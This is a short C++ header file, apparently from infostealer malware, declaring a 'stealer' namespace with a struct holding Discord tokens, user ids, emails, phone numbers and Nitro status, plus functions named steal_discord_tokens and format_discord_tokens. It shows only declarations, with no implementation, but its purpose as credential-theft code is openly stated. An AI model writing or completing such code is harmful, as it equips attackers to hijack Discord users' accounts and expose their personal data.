#pragma once
#include <string>
#include <vector>

namespace stealer {

struct DiscordToken {
    std::string client_name, token, user_id, username, email, phone;
    bool has_nitro; int nitro_type;
};

std::vector<DiscordToken> steal_discord_tokens();
std::string format_discord_tokens(const std::vector<DiscordToken>& tokens);

} // namespace stealer